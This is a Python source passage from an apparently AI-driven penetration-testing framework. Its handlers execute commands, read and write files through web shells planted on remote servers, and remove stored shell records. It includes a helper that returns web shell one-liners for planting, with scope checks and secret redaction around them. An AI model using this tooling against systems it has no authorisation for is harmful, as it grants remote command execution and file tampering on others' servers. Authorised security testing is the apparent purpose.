    sender: Sender | None = None,
) -> tuple[int, str, str]:
    """Execute one command through a registered (re-scoped) WebShell."""
    missing = _store_required(store)
    if missing is not None:
        return missing
    params = dict(proposal.params or {})
    command = params.get("command")
    if command is None:
        command = params.get("cmd")
    if command is None:
        return _error(2, "webshell_exec requires 'command'.")
    command = str(command)
    if not command.strip():
        return _error(2, "webshell_exec requires a non-empty 'command'.")
    if len(command) > MAX_COMMAND_CHARS:
        return _error(
            1, f"command_too_large: command exceeds {MAX_COMMAND_CHARS} characters."
        )
    row, guard_error = _guard_shell(
        proposal, effective_scope, store, params, "webshell_exec"
    )
    if guard_error is not None:
        return guard_error
    assert row is not None
    secrets = _shell_secrets(row)
    try:
        client = _build_client(row, proposal, params, sender)
        text = _redact_text(client.execute(command), secrets)
        status_code = client.last_status_code
        truncated = bool(client.last_truncated)
    except WebShellError as exc:
        return _error(1, _redact_text(str(exc), secrets))
    except Exception as exc:
        return _client_error(exc, secrets)
    last_used_at = _touch_shell(store, str(row.get("shell_id") or ""))
    return _ok(
        {
            "shell_id": str(row.get("shell_id") or ""),
            "url": _redact_url(row.get("url")),
            "shell_type": str(row.get("shell_type") or ""),
            "status_code": int(status_code),
            "output": text,
            "truncated": truncated,
            "last_used_at": last_used_at,
        }
    )


def run_webshell_file(
    proposal: ActionProposal,
    effective_scope: ScopePolicy | None,
    store: StateStore,
    sender: Sender | None = None,
) -> tuple[int, str, str]:
    """Bounded remote file list/read/write through a registered WebShell."""
    missing = _store_required(store)
    if missing is not None:
        return missing
    params = dict(proposal.params or {})
    operation = str(params.get("operation") or "").strip().lower()
    if operation not in ("list", "read", "write"):
        return _error(2, "webshell_file operation must be one of list|read|write.")
    path_value = params.get("path")
    if path_value in (None, ""):
        return _error(2, "webshell_file requires 'path'.")
    path = str(path_value)
    if len(path) > MAX_PATH_CHARS:
        return _error(2, "invalid_path: 'path' is too long.")
    if any(ord(ch) < 32 for ch in path):
        return _error(2, "invalid_path: control characters are not allowed.")
    content: str | None = None
    if operation == "write":
        raw_content = params.get("content")
        if raw_content is None:
            return _error(2, "webshell_file operation='write' requires 'content'.")
        if not isinstance(raw_content, str):
            return _error(2, "content must be a string.")
        content = raw_content
        if len(content.encode("utf-8")) > MAX_FILE_WRITE_BYTES:
            return _error(
                1,
                f"content_too_large: content exceeds {MAX_FILE_WRITE_BYTES} bytes.",
            )
    row, guard_error = _guard_shell(
        proposal, effective_scope, store, params, "webshell_file"
    )
    if guard_error is not None:
        return guard_error
    assert row is not None
    secrets = _shell_secrets(row)
    try:
        client = _build_client(row, proposal, params, sender)
        if operation == "list":
            text = client.file_list(path)
        elif operation == "read":
            text = client.file_read(path)
        else:
            text = client.file_write(path, content or "")
        text = _redact_text(text, secrets)
        status_code = client.last_status_code
        truncated = bool(client.last_truncated)
        write_confirmed = bool(client.last_write_confirmed)
    except WebShellError as exc:
        return _error(1, _redact_text(str(exc), secrets))
    except Exception as exc:
        return _client_error(exc, secrets)
    last_used_at = _touch_shell(store, str(row.get("shell_id") or ""))
    payload: dict[str, Any] = {
        "shell_id": str(row.get("shell_id") or ""),
        "url": _redact_url(row.get("url")),
        "operation": operation,
        "path": path,
        "status_code": int(status_code),
        "last_used_at": last_used_at,
    }
    if operation == "write":
        payload["bytes_written"] = len((content or "").encode("utf-8"))
        payload["confirmed"] = write_confirmed
        payload["output"] = text
    else:
        payload["output"] = text
        payload["truncated"] = truncated
    return _ok(payload)


def run_webshell_remove(
    proposal: ActionProposal,
    effective_scope: ScopePolicy | None,
    store: StateStore,
    sender: Sender | None = None,
) -> tuple[int, str, str]:
    """Delete one WebShell row, or purge every row of the task (cleanup path)."""
    missing = _store_required(store)
    if missing is not None:
        return missing
    params = dict(proposal.params or {})
    shell_id = str(params.get("shell_id") or "").strip()
    purge = _truthy(params.get("purge"))
    try:
        ensure_webshell_schema(store)
        if shell_id:
            row = _load_shell_row(store, shell_id)
            if row is None:
                # Idempotent cleanup: removing an already-gone shell is success.
                return _ok(
                    {
                        "shell_id": shell_id,
                        "removed": False,
                        "removed_count": 0,
                        "not_found": True,
                    }
                )
            if not _truthy(params.get("allow_cross_task")) and str(
                row.get("task_id") or ""
            ) != str(proposal.task_id or ""):
                return _task_denied(
                    "stored WebShell belongs to a different task; pass "
                    "allow_cross_task=true only for authorized cross-task cleanup."
                )
            with store.transaction() as conn:
                cursor = conn.execute(
                    "DELETE FROM webshells WHERE shell_id = ?", (shell_id,)
                )
                removed_count = int(cursor.rowcount)
            return _ok(
                {
                    "shell_id": shell_id,
                    "removed": removed_count > 0,
                    "removed_count": removed_count,
                    "purged": purge,
                }
            )
        if purge:
            with store.transaction() as conn:
                cursor = conn.execute(
                    "DELETE FROM webshells WHERE task_id = ?",
                    (str(proposal.task_id or ""),),
                )
                removed_count = int(cursor.rowcount)
            return _ok(
                {
                    "removed": removed_count > 0,
                    "removed_count": removed_count,
                    "purged": True,
                    "task_id": str(proposal.task_id or ""),
                }
            )
    except Exception as exc:
        return _error(1, f"db_error: {type(exc).__name__}")
    return _error(
        2, "webshell_remove requires 'shell_id' (or purge=true for task cleanup)."
    )


# ---------------------------------------------------------------------------
# Optional helper: minimal server-side payload code ("payload formats")
# ---------------------------------------------------------------------------


def build_shell_code(shell_type: str, cmd_param: str = "cmd") -> str:
    """Return the minimal one-liner source for ``shell_type`` (reference/plant aid).

    The managed request transport is identical for all types; this helper only
    documents the matching server-side ``<cmd_param>``-style payload.
    """
    normalized = str(shell_type or "").strip().lower()
    if normalized not in SHELL_CODE_TEMPLATES:
        raise ValueError(f"unsupported shell_type: {shell_type!r}")
    parameter = str(cmd_param or DEFAULT_CMD_PARAMS[normalized]).strip()
    if not _PARAM_NAME_RE.match(parameter):
        raise ValueError(f"invalid cmd_param: {cmd_param!r}")
    return SHELL_CODE_TEMPLATES[normalized].format(param=parameter)


#: Convenience dispatcher for the tool broker / channel router.
WEBSHELL_HANDLERS: dict[str, Callable[..., tuple[int, str, str]]] = {
    "webshell_add": run_webshell_add,
    "webshell_list": run_webshell_list,
    "webshell_exec": run_webshell_exec,
    "webshell_file": run_webshell_file,
    "webshell_remove": run_webshell_remove,
}


__all__ = [
    "WEBSHELL_TOOL_NAMES",
    "WEBSHELL_HANDLERS",
    "SHELL_TYPES",
    "DEFAULT_CMD_PARAMS",
    "SHELL_CODE_TEMPLATES",
    "WebShellClient",
    "WebShellError",
    "Sender",
    "ensure_webshell_schema",
    "list_webshells",
    "http_send",
    "mask_secret",
    "build_shell_code",
    "run_webshell_add",
    "run_webshell_list",
    "run_webshell_exec",
    "run_webshell_file",
    "run_webshell_remove",
    "MAX_RESPONSE_BYTES",
    "MAX_COMMAND_CHARS",
    "MAX_FILE_WRITE_BYTES",
    "WRITE_OK_MARKER",
    "TRUNCATION_MARKER",
]
